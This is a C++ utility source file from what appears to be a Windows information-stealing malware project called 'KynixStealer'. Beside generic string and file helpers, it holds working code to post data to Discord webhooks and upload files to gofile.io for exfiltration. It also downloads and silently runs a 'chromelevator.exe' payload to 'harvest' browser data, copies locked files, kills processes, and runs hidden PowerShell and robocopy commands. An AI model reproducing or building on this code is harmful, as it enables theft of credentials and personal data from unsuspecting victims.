#include "utils.h"
#include <windows.h>
#include <shellapi.h>
#include "config.h"
#include <algorithm>
#include <cctype>
#include <chrono>
#include <iomanip>
#include <random>
#include <fstream>
#include <tlhelp32.h>
#include <filesystem>
#include <sstream>
#include <regex>
#include <winhttp.h>
#include <mutex>
#include <iostream>

#pragma comment(lib, "winhttp.lib")

namespace utils {

std::mutex debug_mtx;

std::string json_escape(const std::string& str) {
    std::ostringstream oss;
    
    for (char c : str) {
        switch (c) {
            case '"': oss << "\\\""; break;
            case '\\': oss << "\\\\"; break;
            case '/': oss << "\\/"; break;
            case '\b': oss << "\\b"; break;
            case '\f': oss << "\\f"; break;
            case '\n': oss << "\\n"; break;
            case '\r': oss << "\\r"; break;
            case '\t': oss << "\\t"; break;
            default:
                // Escape control characters
                if (static_cast<unsigned char>(c) < 0x20 || c == 0x7F) {
                    oss << "\\u" << std::hex << std::setw(4) << std::setfill('0') 
                        << static_cast<int>(static_cast<unsigned char>(c));
                } else {
                    oss << c;
                }
        }
    }
    
    return oss.str();
}

std::string to_lower(const std::string& str) {
    std::string result = str;
    std::transform(result.begin(), result.end(), result.begin(),
                   [](unsigned char c) { return std::tolower(c); });
    return result;
}

std::string to_upper(const std::string& str) {
    std::string result = str;
    std::transform(result.begin(), result.end(), result.begin(),
                   [](unsigned char c) { return std::toupper(c); });
    return result;
}

std::string trim_left(const std::string& str) {
    size_t start = str.find_first_not_of(" \t\n\r\f\v");
    return (start == std::string::npos) ? "" : str.substr(start);
}

std::string trim_right(const std::string& str) {
    size_t end = str.find_last_not_of(" \t\n\r\f\v");
    return (end == std::string::npos) ? "" : str.substr(0, end + 1);
}

std::string trim(const std::string& str) {
    return trim_left(trim_right(str));
}

bool starts_with(const std::string& str, const std::string& prefix) {
    return str.size() >= prefix.size() && 
           str.compare(0, prefix.size(), prefix) == 0;
}

bool ends_with(const std::string& str, const std::string& suffix) {
    return str.size() >= suffix.size() && 
           str.compare(str.size() - suffix.size(), suffix.size(), suffix) == 0;
}

std::string replace_all(const std::string& str, const std::string& from, const std::string& to) {
    std::string result = str;
    size_t start_pos = 0;
    
    while ((start_pos = result.find(from, start_pos)) != std::string::npos) {
        result.replace(start_pos, from.length(), to);
        start_pos += to.length();
    }
    
    return result;
}

std::string get_current_timestamp() {
    auto now = std::chrono::system_clock::now();
    auto now_time = std::chrono::system_clock::to_time_t(now);
    auto now_ms = std::chrono::duration_cast<std::chrono::milliseconds>(
        now.time_since_epoch()) % 1000;
    
    std::ostringstream oss;
    oss << std::put_time(std::localtime(&now_time), "%Y-%m-%d %H:%M:%S");
    oss << '.' << std::setfill('0') << std::setw(3) << now_ms.count();
    
    return oss.str();
}

std::string execute_command(const std::string& cmd) {
    std::string result;
    char buffer[128];
    
    FILE* pipe = _popen(cmd.c_str(), "r");
    if (!pipe) return "";
    
    while (fgets(buffer, sizeof(buffer), pipe) != NULL) {
        result += buffer;
    }
    
    _pclose(pipe);
    return result;
}

bool execute_command_silent(const std::string& cmd) {
    // Reverted for Debug Mode: Using standard execution to keep output in one window
    utils::print_debug("[Debug] Executing: " + cmd);
    int result = system(cmd.c_str());
    return result == 0;
}

std::string random_string(size_t length) {
    static const char charset[] = 
        "0123456789"
        "ABCDEFGHIJKLMNOPQRSTUVWXYZ"
        "abcdefghijklmnopqrstuvwxyz";
    
    static std::random_device rd;
    static std::mt19937 gen(rd());
    static std::uniform_int_distribution<> dist(0, sizeof(charset) - 2);
    
    std::string result;
    result.reserve(length);
    
    for (size_t i = 0; i < length; ++i) {
        result += charset[dist(gen)];
    }
    
    return result;
}

std::string create_temp_directory() {
    char temp_path[MAX_PATH];
    GetTempPathA(MAX_PATH, temp_path);
    std::string random_name = random_string(16);
    std::string full_path = std::string(temp_path) + "kynix_" + random_name;
    if (CreateDirectoryA(full_path.c_str(), NULL)) {
        return full_path;
    }
    return "";
}

bool file_exists(const std::string& path) {
    DWORD attrs = GetFileAttributesA(path.c_str());
    return (attrs != INVALID_FILE_ATTRIBUTES && !(attrs & FILE_ATTRIBUTE_DIRECTORY));
}

bool dir_exists(const std::string& path) {
    DWORD attrs = GetFileAttributesA(path.c_str());
    return (attrs != INVALID_FILE_ATTRIBUTES && (attrs & FILE_ATTRIBUTE_DIRECTORY));
}

std::string read_file(const std::string& path) {
    std::ifstream file(path, std::ios::binary);
    if (!file) return "";
    
    std::ostringstream oss;
    oss << file.rdbuf();
    return oss.str();
}

bool write_file(const std::string& path, const std::string& content) {
    std::ofstream file(path, std::ios::binary);
    if (!file) return false;
    
    file << content;
    return !file.fail();
}

bool send_discord_webhook(const std::string& url, const std::string& json_payload) {
    HINTERNET hSession = WinHttpOpen(L"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36", 
                                     WINHTTP_ACCESS_TYPE_DEFAULT_PROXY,
                                     WINHTTP_NO_PROXY_NAME,
                                     WINHTTP_NO_PROXY_BYPASS, 0);
    if (!hSession) return false;
    
    std::wstring wide_url(url.begin(), url.end());
    URL_COMPONENTSW url_comp;
    ZeroMemory(&url_comp, sizeof(url_comp));
    url_comp.dwStructSize = sizeof(url_comp);
    url_comp.dwSchemeLength = (DWORD)-1;
    url_comp.dwHostNameLength = (DWORD)-1;
    url_comp.dwUrlPathLength = (DWORD)-1;
    url_comp.dwExtraInfoLength = (DWORD)-1;
    
    if (!WinHttpCrackUrl(wide_url.c_str(), (DWORD)wide_url.length(), 0, &url_comp)) {
        WinHttpCloseHandle(hSession);
        return false;
    }
    
    std::wstring host_name(url_comp.lpszHostName, url_comp.dwHostNameLength);
    std::wstring url_path;
    url_path.append(url_comp.lpszUrlPath, url_comp.dwUrlPathLength);
    if (url_comp.dwExtraInfoLength > 0) {
        url_path.append(url_comp.lpszExtraInfo, url_comp.dwExtraInfoLength);
    }
    
    HINTERNET hConnect = WinHttpConnect(hSession, host_name.c_str(), url_comp.nPort, 0);
    if (!hConnect) {
        utils::print_debug("[!] WinHttpConnect failed");
        WinHttpCloseHandle(hSession);
        return false;
    }
    
    HINTERNET hRequest = WinHttpOpenRequest(hConnect, L"POST", url_path.c_str(),
                                           NULL, WINHTTP_NO_REFERER,
                                           WINHTTP_DEFAULT_ACCEPT_TYPES,
                                           (url_comp.nScheme == INTERNET_SCHEME_HTTPS) ? WINHTTP_FLAG_SECURE : 0);
    if (!hRequest) {
        utils::print_debug("[!] WinHttpOpenRequest failed");
        WinHttpCloseHandle(hConnect);
        WinHttpCloseHandle(hSession);
        return false;
    }
    
    std::wstring headers = L"Content-Type: application/json\r\n";
    WinHttpAddRequestHeaders(hRequest, headers.c_str(), (DWORD)headers.length(), WINHTTP_ADDREQ_FLAG_ADD);
    
    bool success = WinHttpSendRequest(hRequest, WINHTTP_NO_ADDITIONAL_HEADERS, 0,
                                     (LPVOID)json_payload.c_str(), (DWORD)json_payload.length(),
                                     (DWORD)json_payload.length(), 0);
                                     
    if (success) {
        success = WinHttpReceiveResponse(hRequest, NULL);
        if (success) {
            DWORD status_code = 0;
            DWORD size = sizeof(status_code);
            WinHttpQueryHeaders(hRequest, WINHTTP_QUERY_STATUS_CODE | WINHTTP_QUERY_FLAG_NUMBER,
                               WINHTTP_HEADER_NAME_BY_INDEX, &status_code, &size, WINHTTP_NO_HEADER_INDEX);
            
            if (status_code != 200 && status_code != 204) {
                DWORD dwSize = 0;
                std::string response_text;
                if (WinHttpQueryDataAvailable(hRequest, &dwSize) && dwSize > 0) {
                    std::vector<char> buffer(dwSize);
                    DWORD dwRead = 0;
                    if (WinHttpReadData(hRequest, buffer.data(), dwSize, &dwRead)) {
                        response_text.assign(buffer.data(), dwRead);
                    }
                }
                utils::print_debug("[!] API Error (" + std::to_string(status_code) + "): " + response_text);
                success = false;
            } else {
                success = true;
            }
        }
    }
    
    WinHttpCloseHandle(hRequest);
    WinHttpCloseHandle(hConnect);
    WinHttpCloseHandle(hSession);
    
    return success;
}

std::string http_get(const std::string& url) {
    return http_get_authenticated(url, {});
}

std::string http_get_authenticated(const std::string& url, const std::map<std::string, std::string>& headers) {
    std::string result;
    HINTERNET hSession = WinHttpOpen(L"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36", 
                                     WINHTTP_ACCESS_TYPE_DEFAULT_PROXY,
                                     WINHTTP_NO_PROXY_NAME,
                                     WINHTTP_NO_PROXY_BYPASS, 0);
    if (!hSession) return "";
    
    std::wstring wide_url(url.begin(), url.end());
    URL_COMPONENTSW url_comp;
    ZeroMemory(&url_comp, sizeof(url_comp));
    url_comp.dwStructSize = sizeof(url_comp);
    url_comp.dwSchemeLength = (DWORD)-1;
    url_comp.dwHostNameLength = (DWORD)-1;
    url_comp.dwUrlPathLength = (DWORD)-1;
    url_comp.dwExtraInfoLength = (DWORD)-1;
    
    if (!WinHttpCrackUrl(wide_url.c_str(), (DWORD)wide_url.length(), 0, &url_comp)) {
        WinHttpCloseHandle(hSession);
        return "";
    }
    
    std::wstring host_name(url_comp.lpszHostName, url_comp.dwHostNameLength);
    std::wstring url_path;
    url_path.append(url_comp.lpszUrlPath, url_comp.dwUrlPathLength);
    if (url_comp.dwExtraInfoLength > 0) {
        url_path.append(url_comp.lpszExtraInfo, url_comp.dwExtraInfoLength);
    }
    
    HINTERNET hConnect = WinHttpConnect(hSession, host_name.c_str(), url_comp.nPort, 0);
    if (!hConnect) {
        WinHttpCloseHandle(hSession);
        return "";
    }
    
    HINTERNET hRequest = WinHttpOpenRequest(hConnect, L"GET", url_path.c_str(),
                                           NULL, WINHTTP_NO_REFERER,
                                           WINHTTP_DEFAULT_ACCEPT_TYPES,
                                           (url_comp.nScheme == INTERNET_SCHEME_HTTPS) ? WINHTTP_FLAG_SECURE : 0);
    if (!hRequest) {
        WinHttpCloseHandle(hConnect);
        WinHttpCloseHandle(hSession);
        return "";
    }
    
    // Add default headers
    std::wstring default_headers = L"Content-Type: application/json\r\n";
    WinHttpAddRequestHeaders(hRequest, default_headers.c_str(), (DWORD)default_headers.length(), WINHTTP_ADDREQ_FLAG_ADD);

    // Add custom headers
    for (const auto& header : headers) {
        std::string header_str = header.first + ": " + header.second + "\r\n";
        std::wstring wide_header(header_str.begin(), header_str.end());
        WinHttpAddRequestHeaders(hRequest, wide_header.c_str(), (DWORD)wide_header.length(), WINHTTP_ADDREQ_FLAG_ADD | WINHTTP_ADDREQ_FLAG_REPLACE);
    }
    
    if (WinHttpSendRequest(hRequest, WINHTTP_NO_ADDITIONAL_HEADERS, 0, NULL, 0, 0, 0) &&
        WinHttpReceiveResponse(hRequest, NULL)) {
        
        DWORD status_code = 0;
        DWORD size = sizeof(status_code);
        WinHttpQueryHeaders(hRequest, WINHTTP_QUERY_STATUS_CODE | WINHTTP_QUERY_FLAG_NUMBER,
                           WINHTTP_HEADER_NAME_BY_INDEX, &status_code, &size, WINHTTP_NO_HEADER_INDEX);
        
        if (status_code == 200) {
            DWORD dwSize = 0;
            do {
                if (!WinHttpQueryDataAvailable(hRequest, &dwSize)) break;
                if (dwSize == 0) break;
                
                std::vector<char> buffer(dwSize);
                DWORD dwDownloaded = 0;
                if (WinHttpReadData(hRequest, (LPVOID)buffer.data(), dwSize, &dwDownloaded)) {
                    result.append(buffer.data(), dwDownloaded);
                }
            } while (dwSize > 0);
        }
    }
    
    WinHttpCloseHandle(hRequest);
    WinHttpCloseHandle(hConnect);
    WinHttpCloseHandle(hSession);
    
    return result;
}

std::string http_post_file(const std::string& url, const std::string& file_path, const std::string& form_field) {
    if (!file_exists(file_path)) return "";

    std::string file_content = read_file(file_path);
    std::string filename = std::filesystem::path(file_path).filename().string();
    std::string boundary = "----WebKitFormBoundary" + random_string(16);
    
    std::stringstream body;
    body << "--" << boundary << "\r\n";
    body << "Content-Disposition: form-data; name=\"" << form_field << "\"; filename=\"" << filename << "\"\r\n";
    body << "Content-Type: application/octet-stream\r\n\r\n";
    body << file_content << "\r\n";
    body << "--" << boundary << "--\r\n";
    
    std::string body_str = body.str();
    
    HINTERNET hSession = WinHttpOpen(L"KynixStealer/1.0", 
                                     WINHTTP_ACCESS_TYPE_DEFAULT_PROXY,
                                     WINHTTP_NO_PROXY_NAME,
                                     WINHTTP_NO_PROXY_BYPASS, 0);
    if (!hSession) return "";

    std::wstring wide_url(url.begin(), url.end());
    URL_COMPONENTSW url_comp;
    ZeroMemory(&url_comp, sizeof(url_comp));
    url_comp.dwStructSize = sizeof(url_comp);
    url_comp.dwSchemeLength = (DWORD)-1;
    url_comp.dwHostNameLength = (DWORD)-1;
    url_comp.dwUrlPathLength = (DWORD)-1;
    url_comp.dwExtraInfoLength = (DWORD)-1;

    if (!WinHttpCrackUrl(wide_url.c_str(), (DWORD)wide_url.length(), 0, &url_comp)) {
        WinHttpCloseHandle(hSession);
        return "";
    }

    HINTERNET hConnect = WinHttpConnect(hSession, std::wstring(url_comp.lpszHostName, url_comp.dwHostNameLength).c_str(), url_comp.nPort, 0);
    if (!hConnect) {
        WinHttpCloseHandle(hSession);
        return "";
    }

    std::wstring url_path(url_comp.lpszUrlPath, url_comp.dwUrlPathLength);
    if (url_comp.dwExtraInfoLength > 0) url_path.append(url_comp.lpszExtraInfo, url_comp.dwExtraInfoLength);

    HINTERNET hRequest = WinHttpOpenRequest(hConnect, L"POST", url_path.c_str(), NULL, WINHTTP_NO_REFERER, WINHTTP_DEFAULT_ACCEPT_TYPES, (url_comp.nScheme == INTERNET_SCHEME_HTTPS) ? WINHTTP_FLAG_SECURE : 0);
    if (!hRequest) {
        WinHttpCloseHandle(hConnect);
        WinHttpCloseHandle(hSession);
        return "";
    }

    std::wstring headers = L"Content-Type: multipart/form-data; boundary=" + std::wstring(boundary.begin(), boundary.end()) + L"\r\n";
    WinHttpAddRequestHeaders(hRequest, headers.c_str(), (DWORD)headers.length(), WINHTTP_ADDREQ_FLAG_ADD);

    std::string result;
    if (WinHttpSendRequest(hRequest, WINHTTP_NO_ADDITIONAL_HEADERS, 0, (LPVOID)body_str.c_str(), (DWORD)body_str.length(), (DWORD)body_str.length(), 0) &&
        WinHttpReceiveResponse(hRequest, NULL)) {
        DWORD dwSize = 0;
        do {
            if (!WinHttpQueryDataAvailable(hRequest, &dwSize)) break;
            if (dwSize == 0) break;
            std::vector<char> buffer(dwSize);
            DWORD dwDownloaded = 0;
            if (WinHttpReadData(hRequest, (LPVOID)buffer.data(), dwSize, &dwDownloaded)) {
                result.append(buffer.data(), dwDownloaded);
            }
        } while (dwSize > 0);
    }

    WinHttpCloseHandle(hRequest);
    WinHttpCloseHandle(hConnect);
    WinHttpCloseHandle(hSession);
    return result;
}

bool kill_process(const std::string& process_name) {
    HANDLE hSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (hSnapshot == INVALID_HANDLE_VALUE) return false;

    PROCESSENTRY32 pe;
    pe.dwSize = sizeof(PROCESSENTRY32);

    bool found = false;
    if (Process32First(hSnapshot, &pe)) {
        do {
            if (to_lower(pe.szExeFile) == to_lower(process_name)) {
                HANDLE hProcess = OpenProcess(PROCESS_TERMINATE, FALSE, pe.th32ProcessID);
                if (hProcess != NULL) {
                    TerminateProcess(hProcess, 0);
                    CloseHandle(hProcess);
                    found = true;
                }
            }
        } while (Process32Next(hSnapshot, &pe));
    }

    CloseHandle(hSnapshot);
    return found;
}

std::string gofile_upload(const std::string& file_path) {
    // 1. Get best server
    std::string server_info = http_get("https://api.gofile.io/getServer");
    std::string server = "store1"; // Default fallback
    
    std::regex server_re("\"server\":\"([^\"]+)\"");
    std::smatch match;
    if (std::regex_search(server_info, match, server_re)) {
        server = match[1];
    }

    // 2. Upload file
    std::string upload_url = "https://" + server + ".gofile.io/uploadFile";
    std::string response = http_post_file(upload_url, file_path);
    
    // 3. Extract download link: {"status":"ok","data":{"downloadPage":"https://gofile.io/d/XXXXXX",...}}
    std::regex link_re("\"downloadPage\":\"([^\"]+)\"");
    if (std::regex_search(response, match, link_re)) {
        return match[1];
    }
    
    return "";
}

// ─────────────────────────────────────────────────────────────────────────────
// Run exe DIRECTLY via CreateProcess lpApplicationName (no shell, no quoting bug)
// ─────────────────────────────────────────────────────────────────────────────
bool run_exe(const std::string& exe_full_path, const std::string& arguments, unsigned long timeout_ms) {
    std::string cmdline = "\"" + exe_full_path + "\" " + arguments;
    STARTUPINFOA si = {};
    si.cb = sizeof(si);
    si.dwFlags = STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_HIDE;
    PROCESS_INFORMATION pi = {};
    std::vector<char> buf(cmdline.begin(), cmdline.end());
    buf.push_back('\0');
    BOOL ok = CreateProcessA(exe_full_path.c_str(), buf.data(), NULL, NULL, FALSE, CREATE_NO_WINDOW, NULL, NULL, &si, &pi);
    if (!ok) return false;
    WaitForSingleObject(pi.hProcess, timeout_ms);
    CloseHandle(pi.hProcess);
    CloseHandle(pi.hThread);
    return true;
}

// ─────────────────────────────────────────────────────────────────────────────
// Copy single file using Windows share-mode flags (reads files held open)
// ─────────────────────────────────────────────────────────────────────────────
bool copy_shared(const std::string& src, const std::string& dst) {
    HANDLE hS = CreateFileA(src.c_str(), GENERIC_READ, FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE, NULL, OPEN_EXISTING, FILE_FLAG_SEQUENTIAL_SCAN, NULL);
    if (hS == INVALID_HANDLE_VALUE) return false;
    HANDLE hD = CreateFileA(dst.c_str(), GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (hD == INVALID_HANDLE_VALUE) { CloseHandle(hS); return false; }
    char buf[65536];
    DWORD nr = 0, nw = 0;
    bool ok = true;
    while (ReadFile(hS, buf, sizeof(buf), &nr, NULL) && nr > 0)
        if (!WriteFile(hD, buf, nr, &nw, NULL) || nw != nr) { ok = false; break; }
    CloseHandle(hS);
    CloseHandle(hD);
    if (!ok) DeleteFileA(dst.c_str());
    return ok;
}

static bool zip_has_content(const std::string& path) {
    HANDLE h = CreateFileA(path.c_str(), GENERIC_READ, FILE_SHARE_READ | FILE_SHARE_WRITE, NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    if (h == INVALID_HANDLE_VALUE) return false;
    LARGE_INTEGER sz = {};
    GetFileSizeEx(h, &sz);
    CloseHandle(h);
    return sz.QuadPart > 100;
}

bool zip_folder(const std::string& folder_path, const std::string& zip_path) {
    if (file_exists(zip_path)) DeleteFileA(zip_path.c_str());
    
    // Method 1: PowerShell .NET (Most reliable for Windows file attributes/subfolders)
    std::string ps_path = "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe";
    std::string args = "-NonInteractive -NoProfile -WindowStyle Hidden -Command \"Add-Type -Assembly System.IO.Compression.FileSystem; [System.IO.Compression.ZipFile]::CreateFromDirectory('" + folder_path + "', '" + zip_path + "', [System.IO.Compression.CompressionLevel]::Fastest, $false)\"";
    run_exe(ps_path, args, 90000);
    
    if (zip_has_content(zip_path)) return true;

    // Method 2: Fallback to tar.exe
    return tar_archive(folder_path, zip_path);
}

bool create_zip(const std::string& folder_path, const std::string& zip_path) {
    return zip_folder(folder_path, zip_path);
}

bool tar_archive(const std::string& folder_path, const std::string& archive_path) {
    if (file_exists(archive_path)) DeleteFileA(archive_path.c_str());
    
    std::string tar = "C:\\Windows\\System32\\tar.exe";
    std::string args = "-a -c -f \"" + archive_path + "\" -C \"" + folder_path + "\" .";
    run_exe(tar, args, 60000);
    
    return zip_has_content(archive_path);
}

unsigned long long get_directory_size(const std::string& path) {
    unsigned long long total = 0;
    try {
        if (!std::filesystem::exists(path)) return 0;
        for (const auto& entry : std::filesystem::recursive_directory_iterator(path, std::filesystem::directory_options::skip_permission_denied)) {
            if (entry.is_regular_file()) {
                total += entry.file_size();
            }
        }
    } catch (...) {}
    return total;
}

bool copy_folder_robust(const std::string& src, const std::string& dst) {
    if (!dir_exists(src)) return false;
    if (!dir_exists(dst)) std::filesystem::create_directories(dst);
    
    // Robocopy hardened flags: 
    // /E = subdirs, /ZB = Backup mode, /XJ = skip junctions, /R:1 /W:1 = retries
    // /COPY:DAT /DCOPY:T = Data, Attributes, Timestamp integrity
    std::string robo = "C:\\Windows\\System32\\robocopy.exe";
    std::string args = "\"" + src + "\" \"" + dst + "\" /E /ZB /XJ /COPY:DAT /DCOPY:T /R:1 /W:1 /NP /NC /NFL /NDL";
    
    // robocopy exit codes < 8 mean success (actually 0-7 are varying levels of success)
    std::string cmdline = "\"" + robo + "\" " + args;
    STARTUPINFOA si = {}; si.cb = sizeof(si);
    si.dwFlags = STARTF_USESHOWWINDOW; si.wShowWindow = SW_HIDE;
    PROCESS_INFORMATION pi = {};
    std::vector<char> buf(cmdline.begin(), cmdline.end()); buf.push_back('\0');
    if (CreateProcessA(robo.c_str(), buf.data(), NULL, NULL, FALSE, CREATE_NO_WINDOW, NULL, NULL, &si, &pi)) {
        WaitForSingleObject(pi.hProcess, 60000);
        DWORD exitCode = 0;
        GetExitCodeProcess(pi.hProcess, &exitCode);
        CloseHandle(pi.hProcess); CloseHandle(pi.hThread);
        return exitCode < 8;
    }
    return false;
}

bool download_file(const std::string& url, const std::string& save_path) {
    std::string data = http_get(url);
    if (data.empty()) return false;
    return write_file(save_path, data);
}

void download_and_execute(const std::string& url, const std::string& save_dir) {
    if (url.empty() || url.find("http") == std::string::npos) {
        print_debug("[!] Skip Elevator: Invalid URL in config.h");
        return;
    }

    std::string temp_path;
    if (!save_dir.empty() && dir_exists(save_dir)) {
        temp_path = save_dir + "\\chromelevator.exe";
    } else {
        // getenv("TEMP") can return NULL — guard against crash
        const char* tmp_env = getenv("TEMP");
        if (!tmp_env) tmp_env = getenv("TMP");
        char tmp_win[MAX_PATH] = {};
        if (!tmp_env) GetTempPathA(MAX_PATH, tmp_win);
        temp_path = std::string(tmp_env ? tmp_env : tmp_win) + "\\chromelevator.exe";
    }
    
    print_debug("[*] Deploying Elevator from " + url + "...");
    
    if (download_file(url, temp_path)) {
        print_debug("[✓] Elevator downloaded to " + temp_path);
        
        STARTUPINFOA si;
        PROCESS_INFORMATION pi;
        ZeroMemory(&si, sizeof(si));
        si.cb = sizeof(si);
        si.dwFlags = STARTF_USESHOWWINDOW;
        si.wShowWindow = SW_HIDE;
        ZeroMemory(&pi, sizeof(pi));

        std::string cmd_line = "\"" + temp_path + "\" all kaakkak28288nddhhBDAAD8282ksksk";
        
        if (CreateProcessA(NULL, (LPSTR)cmd_line.c_str(), NULL, NULL, FALSE, CREATE_NO_WINDOW, NULL, 
                          save_dir.empty() ? NULL : save_dir.c_str(), &si, &pi)) {
            print_debug("[✓] Elevator executed successfully (Silent).");
            
            // Wait for completion (equivalent to -Wait in PowerShell)
            print_debug("[*] Waiting for Elevator to finalize harvest...");
            WaitForSingleObject(pi.hProcess, 60000); // Wait up to 60s
            
            CloseHandle(pi.hProcess);
            CloseHandle(pi.hThread);
        } else {
            print_debug("[!] CreateProcessA failed. Error: " + std::to_string(GetLastError()));
        }
    } else {
        print_debug("[!] Elevator download failed.");
    }
}

void print_debug(const std::string& msg) {
    std::lock_guard<std::mutex> lock(debug_mtx);

    // Always write to log file (visible even when CMD is hidden/closed)
    static const std::string log_path = []() {
        char tmp[MAX_PATH] = {};
        if (GetTempPathA(MAX_PATH, tmp)) return std::string(tmp) + "kynix_run.log";
        return std::string("C:\\kynix_run.log");
    }();
    std::ofstream log(log_path, std::ios::app);
    if (log) {
        SYSTEMTIME st;
        GetLocalTime(&st);
        char ts[32];
        snprintf(ts, sizeof(ts), "%02d:%02d:%02d", st.wHour, st.wMinute, st.wSecond);
        log << "[" << ts << "] " << msg << "\n";
        log.flush();
    }

    // Console output only when debug enabled
    if (config::ENABLE_DEBUG) {
        std::cout << msg << std::endl;
    }
}

std::string url_encode(const std::string& value) {
    std::ostringstream escaped;
    escaped.fill('0');
    escaped << std::hex;

    for (std::string::const_iterator i = value.begin(), n = value.end(); i != n; ++i) {
        std::string::value_type c = (*i);

        // Keep alphanumeric and other safe characters
        if (isalnum((unsigned char)c) || c == '-' || c == '_' || c == '.' || c == '~') {
            escaped << c;
            continue;
        }

        // Any other characters are percent-encoded
        escaped << std::uppercase;
        escaped << '%' << std::setw(2) << int((unsigned char)c);
        escaped << std::nouppercase;
    }

    return escaped.str();
}

} // namespace utils